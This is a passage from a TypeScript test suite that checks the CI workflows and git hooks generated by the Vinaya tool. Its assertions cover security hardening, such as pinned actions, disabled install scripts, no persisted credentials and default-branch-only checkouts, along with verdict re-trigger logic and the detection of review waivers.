    // A refusal while task Issues remain open is the expected outcome.
    expect(job).toContain('continue-on-error: true')
    // The only write permission is `issues: write`; no pull-request code runs.
    expect(job).toContain('issues: write')
    expect(job).not.toContain('pull-requests: write')
    expect(job).not.toContain('contents: write')
    expect(job).not.toContain('pull_request')
  })

  it('the archivist workflow archives every finished tranche on its daily run', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const wf = generated().get(ARCHIVIST_WORKFLOW_PATH) ?? ''
    const job = wf.split('\n  daily-drift:')[1]?.split('\n  direct-main-push-detection:')[0] ?? ''
    expect(job).toContain("github.event_name == 'schedule'")
    expect(job).toContain('archive tranches --yes')
    // A refusal or failure here must never redden the notification channel.
    const step = job.split('Archive every finished tranche not yet archived')[1] ?? ''
    expect(step).toContain('continue-on-error: true')
  })

  it('the verdict retrigger re-runs ONE run — re-running all fights the concurrency group', async () => {
    // Re-running every matching run puts them all in one concurrency group at
    // once; `cancel-in-progress` then kills all but the last, and cancelled
    // runs report red. Measured on PR #21: one verdict re-ran four runs, three
    // were cancelled, and a PR with a clean APPROVE showed three reds.
    // The concurrency group prevents duplicates; this step only has to tell
    // the one surviving run that a verdict landed.
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const verdict = generated().get(REVIEW_VERDICT_WORKFLOW_PATH) ?? ''

    expect(verdict).not.toContain('for RUN_ID in')
    expect(verdict).not.toContain('RUN_IDS')
    expect(verdict).toContain('set -o pipefail')
    expect(verdict).toContain('jq -sr')
    expect(verdict).toContain('| max_by(.id) // empty')
    expect(verdict).not.toContain('| head -n 1')
    // pull_request_target's run SHA is the default-branch SHA, not the PR
    // head. The immutable run-name carries the PR/head identity instead.
    expect(verdict).toContain('gh api --paginate')
    expect(verdict).toContain('event=pull_request_target')
    expect(verdict).toContain('select(.display_title == $title)')
    expect(verdict).not.toContain('select(.conclusion != "cancelled")')
    expect(verdict).toContain('--arg title "$RUN_TITLE"')
    expect(verdict).not.toContain('gh run list')
    expect(verdict).not.toContain('--commit "$HEAD_SHA"')
    // The `${{ }}` below is GitHub Actions expression syntax in the generated
    // workflow, asserted verbatim. Making it a template literal — biome's
    // suggested fix — would interpolate it away and the assertion would stop
    // testing the emitted text.
    // biome-ignore lint/suspicious/noTemplateCurlyInString: asserts emitted Actions syntax, not a JS template
    expect(verdict).toContain('HEAD_SHA: ${{ needs.evaluate.outputs.sha }}')
    expect(verdict.indexOf('if [ -z "$HEAD_SHA" ]')).toBeLessThan(verdict.indexOf('NEWEST=$(newest_run)'))
    expect(verdict.indexOf('if [ -z "$PR_NUMBER" ]')).toBeLessThan(verdict.indexOf('NEWEST=$(newest_run)'))
  })

  it('the retrigger lookup never requires status == "completed" — a concurrent retrigger racing an in-flight rerun must still find it (O7, PRs #401/#409)', async () => {
    // Runs 33841069791/33841065139 (found live 2026-09-04): two retriggers
    // for the same head raced the same required run; the loser's query
    // landed while the winner's `gh run rerun` had already flipped the run
    // to `in_progress`, so requiring `status == "completed"` made it
    // invisible to the loser entirely, which gave up rather than also
    // trying (harmlessly no-op'ing on) the same run.
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const verdict = generated().get(REVIEW_VERDICT_WORKFLOW_PATH) ?? ''
    expect(verdict).not.toContain('| select(.status == "completed")')
    expect(verdict).toContain('select(.display_title == $title)')
    expect(verdict).toContain('select(.event == "pull_request_target")')
    expect(verdict).not.toContain('select(.conclusion != "cancelled")')
  })

  it('the verdict retrigger fires on BOTH verdicts — the gate must close, not only open', async () => {
    // The required check stores a conclusion, and that stored conclusion
    // guards the merge button. Gating the retrigger on a clean evaluation
    // made it one-way: an APPROVE turned the check green, and a later
    // REQUEST CHANGES re-ran nothing, so it kept reporting green while the
    // PR stayed mergeable. Measured on this repo's own PR #6 — 52 minutes.
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const verdict = generated().get(REVIEW_VERDICT_WORKFLOW_PATH) ?? ''

    expect(verdict).not.toContain("needs.evaluate.result == 'success'")
    expect(verdict).toContain("!cancelled() && needs.evaluate.result != 'skipped'")
    // The output it consumes must be resolved before any repo content is
    // checked out, or a failed evaluation would leave it empty.
    expect(verdict.indexOf('id: pr')).toBeLessThan(verdict.indexOf('actions/checkout@v4'))

    // Outputs can still be empty when Resolve PR head fails; both immutable
    // run-name components must be guarded before querying all workflow runs.
    expect(verdict).toContain('if [ -z "$PR_NUMBER" ]')
    expect(verdict.indexOf('if [ -z "$PR_NUMBER" ]')).toBeLessThan(verdict.indexOf('NEWEST=$(newest_run)'))
  })

  it('ordinary adopter: gains the credential opt-out, and no vendored token', async () => {
    // The adopter shape emits `persist-credentials: false` on all 6 of its
    // checkouts and nothing vendored. The opt-out is deliberate rather than
    // incidental: the checkout default writes GITHUB_TOKEN into .git/config,
    // and no generated job pushes, so no job needs it. Asserted here because
    // an adopter regenerates these files on `upgrade` — a silent change to
    // the adopter shape reaches every install.
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()

    for (const [path, content] of files) {
      if (!content.includes('actions/checkout@v4')) continue
      const checkouts = content.split('actions/checkout@v4').length - 1
      const optOuts = content.split('persist-credentials: false').length - 1
      expect(`${path}: ${optOuts}/${checkouts}`).toBe(`${path}: ${checkouts}/${checkouts}`)
    }

    // Everything the vendored shape adds stays absent — the adopter still
    // pays nothing for a problem it does not have.
    for (const content of files.values()) {
      expect(content).not.toContain('setup-bun')
      expect(content).not.toContain('--ignore-scripts')
      expect(content).not.toContain('Build the vendored Vinaya CLI')
    }
  })

  it('vendoring repo: the build job is hardened — pinned action, no scripts, no creds', async () => {
    // Each of these is a security review finding, and each is invisible to a
    // test that only checks the invocation moved.
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()

    // The first THIRD-PARTY action this generator writes into an adopter repo,
    // in the job that then builds and runs PR code: pinned to a commit, so a
    // repoint of the mutable tag cannot execute new upstream code everywhere.
    // `vinaya-checks.yml` no longer BUILDS its own copy (O2) — it downloads
    // the one `ci.yml` already built — but it still installs (found live:
    // the downloaded `dist/index.js` imports its external, unbundled deps —
    // `gray-matter`, `zod` — from `node_modules` at require time, and
    // nothing else in that job ever populates it), so it still contributes
    // its own setup-bun. `files`/`occurrences` cover the five paths in
    // `WORKFLOWS` above — body-checks.yml is not one of them (see the O2
    // boundary test, which reads it directly for that reason) — so:
    // checks(1) + review(2: the review gate and evidence-fresh jobs) +
    // verdict(1) + archivist(4) = 8.
    expect(occurrences(files, 'oven-sh/setup-bun@v2')).toBe(0)
    expect(occurrences(files, `oven-sh/setup-bun@${SETUP_BUN_SHA}`)).toBe(8)

    // The install runs against the PR's own dependency manifest.
    expect(occurrences(files, 'bun install --frozen-lockfile --ignore-scripts')).toBe(8)
    expect(occurrences(files, 'bun install --frozen-lockfile\n')).toBe(0)

    // O1: every install is preceded by a restore of Bun's own install cache,
    // keyed on the lockfile — so a second workflow on the same commit
    // installs nothing it doesn't already have. `vinaya-checks.yml`'s
    // install (O2, above) gets one too.
    expect(occurrences(files, 'Restore Bun install cache')).toBe(8)
    expect(occurrences(files, 'actions/cache@v4')).toBe(8)
    expect(occurrences(files, `key: bun-\${{ runner.os }}-\${{ hashFiles('bun.lock', 'bun.lockb') }}`)).toBe(8)

    // Default checkout writes GITHUB_TOKEN into .git/config as an http
    // extraheader — in the same workspace the build then executes.
    for (const [path, content] of files) {
      if (!content.includes('actions/checkout@v4')) continue
      const checkouts = content.split('actions/checkout@v4').length - 1
      const optOuts = content.split('persist-credentials: false').length - 1
      expect(`${path}: ${optOuts}/${checkouts}`).toBe(`${path}: ${checkouts}/${checkouts}`)
    }
  })

  it('vendoring repo: builds and invokes its OWN CLI by path, never npx', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()

    // All fourteen invocations move — none left on the broken path. The
    // "Export task-log artifact" step task-log-v1 task 4 added is deleted
    // outright (task-files-v1 6, O1/O2).
    expect(occurrences(files, 'npx --yes @attalabs/vinaya')).toBe(0)
    expect(occurrences(files, VENDORED_BIN)).toBe(14)
    // Every job in `WORKFLOWS` installs and builds its own copy (8 — see
    // the setup-bun count above).
    expect(occurrences(files, `oven-sh/setup-bun@${SETUP_BUN_SHA}`)).toBe(8)
    expect(occurrences(files, 'bun run --cwd apps/cli build')).toBe(8)

    // Per-file: the exact subcommands, in the built-binary shape.
    const checks = files.get(CHECKS_WORKFLOW_PATH) ?? ''
    const review = files.get(REVIEW_WORKFLOW_PATH) ?? ''
    const verdict = files.get(REVIEW_VERDICT_WORKFLOW_PATH) ?? ''
    const archivist = files.get(ARCHIVIST_WORKFLOW_PATH) ?? ''
    // The vendored shape pipes through the same tee/step-summary capture as
    // the published shape — the summary is shape-independent.
    expect(checks).toContain(`${VENDORED_BIN} check --all --diff-only | tee vinaya-check-output.txt`)
    expect(checks).toContain('GITHUB_STEP_SUMMARY')
    expect(review).toContain(`${VENDORED_BIN} check review-gate`)
    expect(verdict).toContain(`${VENDORED_BIN} check review-gate`)
    expect(archivist).toContain(`${VENDORED_BIN} archive --merge-sha=${SIGIL}{{ github.sha }}`)
    expect(archivist).toContain('bun harness/processes/vinaya-strict/gates/ring2-audits/audit.ts --only=dead-branches')
    expect(archivist).toContain(
      `bun harness/processes/vinaya-strict/gates/ring2-audits/audit.ts --only=direct-push --sha=${SIGIL}{{ github.sha }}`
    )
    expect(occurrences(new Map([[ARCHIVIST_WORKFLOW_PATH, archivist]]), 'setup-bun')).toBe(4)

    // `vinaya-checks.yml` builds its own copy at pull-request trust, before
    // it runs any check, and looks up no other run's build.
    expect(checks).toContain('oven-sh/setup-bun')
    expect(checks).toContain('bun install --frozen-lockfile --ignore-scripts')
    expect(checks).toContain('- name: Build the vendored Vinaya CLI')
    expect(checks).toContain('bun run --cwd apps/cli build')
    expect(checks.indexOf('bun run --cwd apps/cli build')).toBeLessThan(checks.indexOf(`${VENDORED_BIN} check --all`))
    expect(checks).not.toContain('Find the shared CLI build')
    expect(checks).not.toContain('download-artifact')
    expect(checks).not.toContain('actions/workflows/ci.yml/runs')
    const checksPermissions = checks.slice(checks.indexOf('permissions:'), checks.indexOf('steps:'))
    expect(checksPermissions).not.toContain('actions: read')
  })

  it('no generated workflow downloads an artifact except body-checks, which takes only its own forge snapshot', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()
    for (const name of [
      CHECKS_WORKFLOW_PATH,
      REVIEW_WORKFLOW_PATH,
      ARCHIVIST_WORKFLOW_PATH,
      REVIEW_VERDICT_WORKFLOW_PATH
    ]) {
      const content = files.get(name) ?? ''
      expect(`${name}: ${content.includes('download-artifact')}`).toBe(`${name}: false`)
      expect(`${name}: ${content.includes('actions: read')}`).toBe(`${name}: false`)
    }
    // Not in `generated()`'s WORKFLOWS list — read directly so `?? ''`
    // never silently makes this assertion trivially pass on a missing file.
    const bodyChecks = readFileSync(join(root, BODY_CHECKS_WORKFLOW_PATH), 'utf-8')
    expect(bodyChecks).not.toContain('run-id:')
    expect(bodyChecks).toContain(`name: ${FORGE_SNAPSHOT_ARTIFACT_NAME}`)
  })

  it('every env: wiring survives in BOTH shapes', async () => {
    // PR_BODY/PR_NUMBER are what make the checks EVALUATE rather than pass
    // vacuously. BRANCH remains content-check input but is deliberately
    // absent from authority workflows: a contributor chooses the head ref.
    for (const vendored of [false, true]) {
      rmSync(root, { recursive: true, force: true })
      mkdirSync(root, { recursive: true })
      if (vendored) vendorVinaya()
      await captureStdout(() => runInit(['--yes'], makeDeps()))
      const files = generated()
      const checks = files.get(CHECKS_WORKFLOW_PATH) ?? ''
      const review = files.get(REVIEW_WORKFLOW_PATH) ?? ''
      const verdict = files.get(REVIEW_VERDICT_WORKFLOW_PATH) ?? ''

      // PR_BODY is read live over REST, never from the event payload.
      expect(checks).not.toContain('github.event.pull_request.body')
      expect(checks).toContain('gh api "repos/{owner}/{repo}/pulls/$PR_NUMBER"')
      expect(checks).toContain(expr('PR_NUMBER', 'github.event.pull_request.number'))
      expect(checks).toContain(expr('BRANCH', 'github.head_ref'))
      expect(review).toContain(expr('PR_NUMBER', 'github.event.pull_request.number'))
      expect(verdict).toContain(expr('PR_NUMBER', 'steps.pr.outputs.number'))
      expect(verdict).toContain(expr('PR_NUMBER', 'needs.evaluate.outputs.number'))
      // The review gate job never sees the head ref. The evidence-fresh job
      // carries it once, on the shared pull request read, where it only
      // decides whether that read waits for the body's `Closes #N`; the
      // check step itself never receives it.
      const [reviewGateJob = '', evidenceFreshJob = ''] = review.split('\n  vinaya-evidence-fresh:')
      expect(reviewGateJob).not.toContain('BRANCH:')
      expect(evidenceFreshJob.split('BRANCH:').length - 1).toBe(1)
      expect(evidenceFreshJob.slice(evidenceFreshJob.indexOf('- name: Evidence freshness'))).not.toContain('BRANCH:')
      expect(verdict).not.toContain('BRANCH:')
      expect(verdict).not.toContain('headRefName')
      // GH_TOKEN on every step that talks to the forge: checks 3 (read the
      // pull request over REST, write the forge snapshot, run checks), review 7 (read the
      // pull request over REST, write the forge snapshot, review gate; and
      // for evidence-fresh: read the pull request over REST, write the forge
      // snapshot, fetch the head's commits, evidence freshness),
      // verdict 4 (read the pull request over REST, write the forge
      // snapshot, evaluate, retrigger), archivist 6 (archive, the O4
      // self-archive step, the issue-closed self-archive step, dead-branch
      // audit, the daily tranche catch-up, direct-push audit), plus each
      // job's failure-only budget step and its two GraphQL budget steps
      // (start and end): checks 1 + 2, review 2 + 4, verdict 2 + 4,
      // archivist 4 + 8.
      expect(occurrences(files, expr('GH_TOKEN', 'secrets.GITHUB_TOKEN'))).toBe(47)
    }
  })

  it('review authority executes only trusted default-branch code in BOTH shapes', async () => {
    for (const vendored of [false, true]) {
      rmSync(root, { recursive: true, force: true })
      mkdirSync(root, { recursive: true })
      if (vendored) vendorVinaya()
      await captureStdout(() => runInit(['--yes'], makeDeps()))
      const files = generated()
      const review = files.get(REVIEW_WORKFLOW_PATH) ?? ''
      const verdict = files.get(REVIEW_VERDICT_WORKFLOW_PATH) ?? ''
      const [evaluate = '', retrigger = ''] = verdict.split('\n  retrigger:')

      expect(review).toContain('pull_request_target:')
      expect(review).not.toContain('\n  pull_request:\n')
      expect(review).toContain('run-name: "Vinaya Review Gate PR #')
      for (const trustedJob of [review, evaluate]) {
        expect(trustedJob).toContain(expr('ref', 'github.event.repository.default_branch'))
        expect(trustedJob).not.toContain(expr('ref', 'github.event.pull_request.head.sha'))
        expect(trustedJob).not.toContain(expr('ref', 'steps.pr.outputs.sha'))
        expect(trustedJob).not.toContain('refs/pull/')
        expect(trustedJob).not.toContain('Adopter CI setup')
        expect(trustedJob).not.toContain('pull-requests: write')
        expect(trustedJob).not.toContain('contents: write')
      }
      expect(retrigger).not.toContain('actions/checkout')
      expect(retrigger).not.toContain('check review-gate')

      if (vendored) {
        expect(review).toContain('Build the trusted Vinaya CLI')
        expect(evaluate).toContain('Build the trusted Vinaya CLI')
      } else {
        expect(review).toContain(`${PUBLISHED_RUN} check review-gate`)
        expect(evaluate).toContain(`${PUBLISHED_RUN} check review-gate`)
      }
    }
  })

  it('O3: the review gate never builds on an ordinary push — its first step gates on a VERDICT: comment or waiver label, no checkout before it', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()
    const review = files.get(REVIEW_WORKFLOW_PATH) ?? ''

    const gateIdx = review.indexOf('Require a verdict or waiver before building')
    const checkoutIdx = review.indexOf('actions/checkout@v4')
    const buildIdx = review.indexOf('Build the trusted Vinaya CLI')
    expect(gateIdx).toBeGreaterThan(-1)
    // The gate step is the FIRST step in the job — before any checkout or
    // build — so an ordinary push (opened/synchronize/reopened/labeled/
    // unlabeled) with neither a verdict nor the waiver label yet never pays
    // for either.
    expect(gateIdx).toBeLessThan(checkoutIdx)
    expect(checkoutIdx).toBeLessThan(buildIdx)
    expect(review).toContain('gh api "repos/{owner}/{repo}/pulls/$PR_NUMBER"')
    expect(review).not.toContain('gh pr view')
    expect(review.indexOf('Read the pull request over REST')).toBeLessThan(gateIdx)
    expect(review).toContain('exit 1')
    // One job, one required check-run name — never a second job/name.
    expect(occurrences(new Map([[REVIEW_WORKFLOW_PATH, review]]), '\n  vinaya-review:')).toBe(1)
    expect(occurrences(new Map([[REVIEW_WORKFLOW_PATH, review]]), 'name: vinaya review gate')).toBe(1)
  })

  it('the waiting gate says nothing was judged and what to do, and fails in the same cases as before', async () => {
    for (const vendored of [false, true]) {
      rmSync(root, { recursive: true, force: true })
      mkdirSync(root, { recursive: true })
      if (vendored) vendorVinaya()
      await captureStdout(() => runInit(['--yes'], makeDeps()))
      const review = parse(generated().get(REVIEW_WORKFLOW_PATH) ?? '') as {
        on: unknown
        jobs: Record<string, { permissions: unknown; steps: { name?: string; if?: string; run?: string }[] }>
      }
      const job = review.jobs['vinaya-review']
      const step = job?.steps.find((s) => s.name === 'Require a verdict or waiver before building')
      const run = step?.run ?? ''

      const runStep = (comments: string[], labels: string[]) => {
        const raw = join(root, 'runner-temp', 'vinaya-forge-snapshot', 'raw')
        mkdirSync(raw, { recursive: true })
        writeFileSync(join(raw, 'pull-comments.json'), JSON.stringify([comments.map((body) => ({ body }))]))
        writeFileSync(join(raw, 'pull.json'), JSON.stringify({ labels: labels.map((name) => ({ name })) }))
        // The shell flags the runner gives a `run:` step that names no shell.
        return spawnSync('bash', ['-e', '-c', run], {
          encoding: 'utf-8',
          env: { ...process.env, RUNNER_TEMP: join(root, 'runner-temp'), PR_NUMBER: '7' }
        })
      }
      const annotations = (output: string) => output.split('\n').filter((line) => line.startsWith('::error'))

      const waiting = runStep(['Looks good to me.'], ['bug'])
      expect(waiting.status).toBe(1)
      const lines = annotations(`${waiting.stdout}\n${waiting.stderr}`)
      expect(lines).toHaveLength(1)
      const [line] = lines
      expect(line).toStartWith('::error title=Waiting for review::')
      const command = vendored ? 'bun apps/cli/src/index.ts vibe ship' : `${PUBLISHED_RUN} vibe ship`
      for (const phrase of [
        'No review has been posted on pull request #7 yet',
        'nothing was judged and no fault was found',
        "runs again by itself when Vinaya's reviewers post their verdicts",
        "GitHub's own Approve button does not count",
        command,
        'a pull request of its own',
        'a person listed under principals',
        WAIVER_LABEL_REVIEW
      ]) {
        expect(line).toContain(phrase)
      }
      // The quoted command is one the command line accepts as written, not only one that names it.
      const quoted = line?.split("running '")[1]?.split("'")[0] ?? ''
      expect(parseVibeShipArgs(quoted.split('vibe ship')[1]?.trim().split(' ') ?? [])).toEqual({ agent: 'claude' })

      for (const passing of [runStep(['VERDICT: APPROVE'], []), runStep([], [WAIVER_LABEL_REVIEW])]) {
        expect(passing.status).toBe(0)
        expect(annotations(`${passing.stdout}\n${passing.stderr}`)).toEqual([])
      }

      expect(run).toContain('if [ "$HAS_VERDICT" != "true" ] && [ "$HAS_WAIVER_LABEL" != "true" ]; then')
      expect(step?.if).toBeUndefined()
      expect(review.on).toEqual({
        pull_request_target: { types: ['opened', 'synchronize', 'reopened', 'edited', 'labeled', 'unlabeled'] }
      })
      expect(job?.permissions).toEqual({ contents: 'read', 'pull-requests': 'read', issues: 'read', checks: 'read' })
    }
  })

  it('the review workflow runs evidence-fresh on every push and body edit, from default-branch code only, in BOTH shapes', async () => {
    for (const vendored of [false, true]) {
      rmSync(root, { recursive: true, force: true })
      mkdirSync(root, { recursive: true })
      if (vendored) vendorVinaya()
      await captureStdout(() => runInit(['--yes'], makeDeps()))
      const review = generated().get(REVIEW_WORKFLOW_PATH) ?? ''
      const only = new Map([[REVIEW_WORKFLOW_PATH, review]])

      // One review gate job and name, one evidence-fresh job and name.
      expect(occurrences(only, '\n  vinaya-review:')).toBe(1)
      expect(occurrences(only, 'name: vinaya review gate')).toBe(1)
      expect(occurrences(only, '\n  vinaya-evidence-fresh:')).toBe(1)
      expect(occurrences(only, 'name: vinaya check evidence-fresh')).toBe(1)

      // A push runs it; the body edit that names the pushed head re-runs it.
      const parsed = parse(review) as {
        on: { pull_request_target: { types: string[] } }
        jobs: Record<
          string,
          {
            if?: unknown
            steps: Array<{
              name?: string
              uses?: string
              run?: string
              with?: Record<string, unknown>
              env?: Record<string, string>
            }>
          }
        >
      }
      expect(parsed.on.pull_request_target.types).toContain('synchronize')
      expect(parsed.on.pull_request_target.types).toContain('edited')

      // No `if:`: a skipped job reports success for the same head.
      const job = parsed.jobs['vinaya-evidence-fresh']
      expect(job).toBeDefined()
      expect(job?.if).toBeUndefined()
      const steps = job?.steps ?? []

      // Default-branch checkout only — never the head or merge ref.
      const checkouts = steps.filter((step) => step.uses === 'actions/checkout@v4')
      expect(checkouts).toHaveLength(1)
      expect(checkouts[0]?.with?.ref).toBe(`${SIGIL}{{ github.event.repository.default_branch }}`)
      expect(checkouts[0]?.with?.['persist-credentials']).toBe(false)
      const [, evidenceFreshJob = ''] = review.split('\n  vinaya-evidence-fresh:')
      expect(evidenceFreshJob).not.toContain('refs/pull/')
      expect(evidenceFreshJob).not.toContain(expr('ref', 'github.event.pull_request.head.sha'))
      expect(evidenceFreshJob).not.toContain('git checkout')
      expect(evidenceFreshJob).not.toContain('git config')

      // The head is fetched by sha as git objects, with the token scoped to
      // that one command.
      const fetch = steps.find((step) => step.name === 'Fetch the pull request head as git objects')
      expect(fetch?.run).toContain('git fetch --no-tags --quiet origin "$HEAD_SHA"')
      expect(fetch?.run).toContain('GIT_CONFIG_COUNT=1')
      expect(fetch?.run).toContain('git cat-file -e "$HEAD_SHA^{commit}"')

      // The body comes from the same read the checks workflow uses, exported
      // as PR_BODY before the check runs.
      const names = steps.map((step) => step.name ?? step.uses ?? '')
      const readIdx = names.indexOf('Read the pull request over REST')
      const snapshotIdx = names.indexOf('Write the forge snapshot')
      const fetchIdx = names.indexOf('Fetch the pull request head as git objects')
      const checkIdx = names.indexOf('Evidence freshness')
      expect(readIdx).toBeGreaterThan(-1)
      expect(readIdx).toBeLessThan(snapshotIdx)
      expect(snapshotIdx).toBeLessThan(fetchIdx)
      expect(fetchIdx).toBeLessThan(checkIdx)
      expect(steps[snapshotIdx]?.run).toContain('echo "PR_BODY<<$DELIM"')

      const check = steps[checkIdx]
      expect(check?.run).toBe(
        vendored ? `${VENDORED_BIN} check evidence-fresh` : `${PUBLISHED_RUN} check evidence-fresh`
      )
      expect(check?.env?.PR_NUMBER).toBe(`${SIGIL}{{ github.event.pull_request.number }}`)
      expect(check?.env?.BASE_SHA).toBe(`${SIGIL}{{ github.event.pull_request.base.sha }}`)
      expect(check?.env?.GH_TOKEN).toBe(`${SIGIL}{{ secrets.GITHUB_TOKEN }}`)
      expect(check?.env).not.toHaveProperty('BRANCH')
    }
  })

  it('O1/O2 (task-run-v1 18, #525): the pre-check honours the review waiver, its label and verdict-marker conditions derived from the same constants `check-review-gate.ts` uses', async () => {
    // #525: PR #517 (Version Packages, carrying `vinaya/waiver:review`) went
    // red at this gate in four seconds — the pre-check task 16 added never
    // learned the waiver the full gate downstream already honours. The
    // pre-check must now also build (and hand off to the real gate) on an
    // unverified label alone, without duplicating the label string or the
    // verdict marker as a second hand-typed literal.
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const files = generated()
    const review = files.get(REVIEW_WORKFLOW_PATH) ?? ''

    expect(review).not.toContain('contains("VERDICT")')

    // Source-level guarantee (round 2, MAJOR finding): a generated-text
    // match alone cannot tell "imports the shared constant" apart from "a
    // hand-typed literal that happens to equal today's value" — both
    // produce byte-identical output. Reading the generator's OWN source and
    // asserting it imports and splices these two identifiers closes that
    // gap: a regression that reverts to a hand-typed copy (even one that
    // still matches VERDICT_MARKER_SOURCE/WAIVER_LABEL_REVIEW's current
    // value) drops the identifier from the source and fails here.
    const generatorSource = readFileSync(
      join(import.meta.dir, '..', '..', '..', 'harness/processes/vinaya-strict/integration/artifacts.ts'),
      'utf-8'
    )
    expect(generatorSource).toMatch(
      /import\s*\{[^}]*VERDICT_MARKER_SOURCE[^}]*\}\s*from\s*'\.\.\/tools\/task-contract\/verdict-extraction'/
    )
    expect(generatorSource).toMatch(
      /import\s*\{[^}]*WAIVER_LABEL_REVIEW[^}]*\}\s*from\s*'\.\.\/tools\/task-contract\/waiver-label'/
    )
    expect(generatorSource).toContain('jqStringEscape(VERDICT_MARKER_SOURCE)')
    expect(generatorSource).toContain('${WAIVER_LABEL_REVIEW}')

    // O2: both conditions are DERIVED from the imported constants at
    // generation time, not a second literal — reproduce the generator's own
    // `jqStringEscape` (double every backslash so jq's string parser
    // reconstructs the exact regex source) and confirm the generated text
    // equals that derivation, not a value that merely happens to match.
    const jqStringEscape = (regexSource: string): string => regexSource.replace(/\\/g, '\\\\')

    expect(review).toContain(`"${WAIVER_LABEL_REVIEW}"`)

    const verdictJqExpr = `[.[][] | (.body // "") | select((. / "\\n") | any(test("${jqStringEscape(VERDICT_MARKER_SOURCE)}")))] | length > 0`
    expect(review).toContain(verdictJqExpr)

    const labelJqExpr = `[.labels[].name == "${WAIVER_LABEL_REVIEW}"] | any`
    expect(review).toContain(labelJqExpr)

    // Three fixtures (O1), the jq expressions run for real against each:
    // neither marker nor label present — red, stays unbuilt; the label alone
    // (unverified) — builds; a real verdict alone — builds.
    // The read step writes the comment pages (`gh api --paginate --slurp`)
    // and the pull request object as separate files; each expression reads
    // its own, so the fixtures below are split the same way.
    const runJqOn = (jqExpr: string, input: unknown): string =>
      execFileSync('jq', [jqExpr], { input: JSON.stringify(input), encoding: 'utf8' }).trim()
    const runJq = (jqExpr: string, fixture: { comments: unknown[]; labels?: unknown[] }): string =>
      runJqOn(jqExpr, jqExpr === verdictJqExpr ? [fixture.comments] : { labels: fixture.labels ?? [] })

    const neither = { comments: [{ body: 'just discussion, no verdict here' }], labels: [] }
    expect(runJq(verdictJqExpr, neither)).toBe('false')
    expect(runJq(labelJqExpr, neither)).toBe('false')

    const labelOnly = {
      comments: [{ body: 'just discussion, no verdict here' }],
      labels: [{ name: 'vinaya/waiver:review' }]
    }
    expect(runJq(verdictJqExpr, labelOnly)).toBe('false')
    expect(runJq(labelJqExpr, labelOnly)).toBe('true')

    const verdictOnly = { comments: [{ body: 'some discussion\nVERDICT: PASS\nJudged head: abc123' }], labels: [] }
    expect(runJq(verdictJqExpr, verdictOnly)).toBe('true')
    expect(runJq(labelJqExpr, verdictOnly)).toBe('false')

    // The marker itself still rejects a bare mention and a
    // blockquoted/list-item/heading mention, exactly as before.
    const runJqVerdict = (body: string): string => runJq(verdictJqExpr, { comments: [{ body }] })
    expect(runJqVerdict('this checks for a VERDICT: comment in prose')).toBe('false')
    expect(runJqVerdict('**VERDICT: APPROVE**')).toBe('true')
    expect(runJqVerdict('> VERDICT: APPROVE')).toBe('false')
    expect(runJqVerdict('# VERDICT: APPROVE')).toBe('false')
  })

  it('the hook stubs resolve the vendored bin too (atta-labs/attalabs#935 corrects this case)', async () => {
    // This test previously asserted the opposite — "a vendoring repo's hooks
    // stay exactly as they are" — which was #929's stated scope: workflows
    // only. That scope left the two hook emitters on the published spec, and
    // in a vendoring repo the published spec cannot resolve: npm matches the
    // package NAME against the local member and execs its unbuilt bin, so
    // `|| exit 1` blocked every commit and push. #935 is that remainder.
    // The version pin the old assertion protected is unrelated to this, and
    // still holds for the ordinary adopter — asserted below and in the two
    // `selfHost: null` hook tests above.
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const hook = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    expect(hook).toContain('bun harness/processes/vinaya-strict/checks/check.ts')
    expect(hook).not.toContain('npx --yes')
  })
})

describe('generated pre-commit hook: --skip-full (#397 round 2)', () => {
  it('pre-commit carries --skip-full; pre-push does not', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const preCommit = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    expect(preCommit).toContain('check --all --diff-only --local --skip-full')
    expect(prePush).not.toContain('--skip-full')
  })
})

describe('generated pre-push hook: stdin forwarded as VINAYA_PUSH_REFS (#407 O2)', () => {
  it('reads its own stdin and exports it before running the check', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    expect(prePush).toContain('VINAYA_PUSH_REFS="$(cat)"')
    expect(prePush).toContain('export VINAYA_PUSH_REFS')
    // The read/export must precede the check invocation, not follow it.
    expect(prePush.indexOf('VINAYA_PUSH_REFS="$(cat)"')).toBeLessThan(prePush.indexOf('check --all --local'))
  })

  it('pre-commit does not forward stdin — it never runs on a push', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const preCommit = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    expect(preCommit).not.toContain('VINAYA_PUSH_REFS')
  })
})

describe('generated pre-push hook: affected tests (#407 O4)', () => {
  function vendorVinaya(): void {
    writeFileSync(
      join(root, 'package.json'),
      `${JSON.stringify({ name: 'vinaya', private: true, workspaces: ['apps/*', 'packages/*'] }, null, 2)}\n`
    )
    mkdirSync(join(root, 'apps/cli'), { recursive: true })
    writeFileSync(
      join(root, 'apps/cli/package.json'),
      `${JSON.stringify({ name: '@attalabs/vinaya', version: '0.4.6', bin: { vinaya: './dist/index.js' } }, null, 2)}\n`
    )
  }

  it('runs Biome (O5) as the hook literal first step, then the check, then typecheck + the file-level test selector (O6), with no --concurrency=1 (O7) — vendored repo only', async () => {
    vendorVinaya()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const prePush = readFileSync(join(root, '.husky/pre-push'), 'utf-8')
    expect(prePush).toContain(
      'if echo "$VINAYA_CHANGED_FILES" | xargs bunx biome check --no-errors-on-unmatched --; then VINAYA_STEP=pass; else VINAYA_STEP=fail; fi'
    )
